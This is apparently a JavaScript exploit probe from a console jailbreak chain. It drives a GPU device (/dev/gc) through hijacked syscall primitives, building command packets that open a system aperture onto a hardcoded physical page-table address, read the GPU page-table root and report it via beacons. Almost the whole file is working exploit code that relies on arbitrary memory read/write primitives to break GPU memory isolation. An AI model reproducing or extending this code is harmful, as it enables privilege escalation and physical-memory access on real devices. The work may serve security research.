// probe563 — system-aperture identity oracle, hardcoded PT PA, single chain.
//
// probe562 confirmed the live vmid0 PT base twice: 0x28eb = 0x64de0005
// (PA 0x64de0000).  probe562 v2 also showed that a completed activation-only
// chain could still be followed by a console die, and v1 (no aperture) died at
// the same "after round 2" phase.  This probe removes the second-round
// variable:
//   - hardcode PT PA 0x64de0000 (the boot is deterministic; confirmed twice)
//   - run the whole aperture + read + close in ROUND 1, the first frame round
//   - POC_QUIET suppresses the 27 synchronous POC_RESULT POSTs after the chain
//   - emit the result as a synchronous VERDICT immediately in poc_done, then
//     stop the round loop
//
// Expected: 0x226e = 0x00400000, the high dword of the vmid0 PT root entry 0
// fill 0x40000000000000 (PT+0 is 0).
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const MEM_LO = 0x00144000, MEM_HI = 0x000000f8; // GPU VA 0xf800144000
const PT_PA = 0x64de0000;                        // probe562, twice
const WIN = (PT_PA / 0x40000) >>> 0;             // 0x1937 -> [0x64dc0000,0x64e00000)
const RDVA = PT_PA + 4;
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = true;

let P = 0, C = 0, ro = 0, fd = -1;
let F = [];
let val = -2;

function zero(f) { for (let i = 0; i < 72; i++) write8(f + i, 0); }
function wr(f, value) { // WRITE_DATA dst_sel=2 -> GPU VA MEM
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000);
  write32(f + 0x38, 0xc0001000); write32(f + 0x3c, 0);
  write32(f + 0x04, 0xc0033700); write32(f + 0x08, 0x00000200);
  write32(f + 0x0c, MEM_LO); write32(f + 0x10, MEM_HI); write32(f + 0x14, value);
  write32(f + 0x18, 0xc0001000); write32(f + 0x1c, 0);
}
function cpm(f, lo, hi, dst) { // COPY_DATA src_sel=2 (TC/L2 VA) -> register
  zero(f);
  write32(f + 0x30, 0x80000000); write32(f + 0x34, 0x80000000);
  write32(f + 0x38, 0xc0011000); write32(f + 0x3c, 0);
  write32(f + 0x04, 0x80000000); write32(f + 0x08, 0xc0044000);
  write32(f + 0x0c, 0x00100002); write32(f + 0x10, lo); write32(f + 0x14, hi);
  write32(f + 0x18, dst); write32(f + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  for (let i = 0; i < 10; i++) F.push(malloc(72));
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function val32() { return Number((u64(ro) >> 8n) & 0xffffffffn) >>> 0; }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (f, tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, f], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = () => ({ address: t.errno_fn, args: [], tag: 'errno' });

  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER()];
  if (R === 1) {
    beacon('VERDICT', `P563START|ptpa=0x${PT_PA.toString(16)}|win=0x${(WIN * 0x40000).toString(16)}|calls=29`);
    flush_beacons();
    const rdLo = RDVA >>> 0, rdHi = Math.floor(RDVA / 0x100000000) >>> 0;
    // open: LOW first (HIGH=0 keeps it closed), then HIGH
    wr(F[1], WIN); cpm(F[2], MEM_LO, MEM_HI, 0x2985);
    wr(F[3], (WIN + 1) >>> 0); cpm(F[4], MEM_LO, MEM_HI, 0x2986);
    // read PT+4 through the aperture
    cpm(F[5], rdLo, rdHi, 0x226e);
    // close: HIGH=0 first, then restore LOW=1
    wr(F[6], 0); cpm(F[7], MEM_LO, MEM_HI, 0x2986);
    wr(F[8], 1); cpm(F[9], MEM_LO, MEM_HI, 0x2985);
    const c = [];
    for (let i = 1; i <= 9; i++) { c.push(FR(F[i], 'f' + i)); c.push(RD('r' + i)); c.push(CL('c' + i)); }
    c.push(RD('res')); c.push(ER());
    return c;
  }
  return [ER()];
}
function poc_done() {
  const R = globalThis.POC_ROUND;
  if (R === 0) { const v = globalThis.POC_PREV; fd = v[1] === null || v[1] === undefined ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) {
    val = val32();
    beacon('VERDICT', `P563|ptpa=0x${PT_PA.toString(16)}|win=0x${(WIN * 0x40000).toString(16)}` +
      `|rd=0x${RDVA.toString(16)}|val=0x${(val >>> 0).toString(16)}|ident=${val === 0x00400000 ? 1 : 0}` +
      `|raw=${u64(ro).toString(16)}`);
    flush_beacons();
    return true; // stop before the next round
  }
  return false;
}
function poc_finish() {}
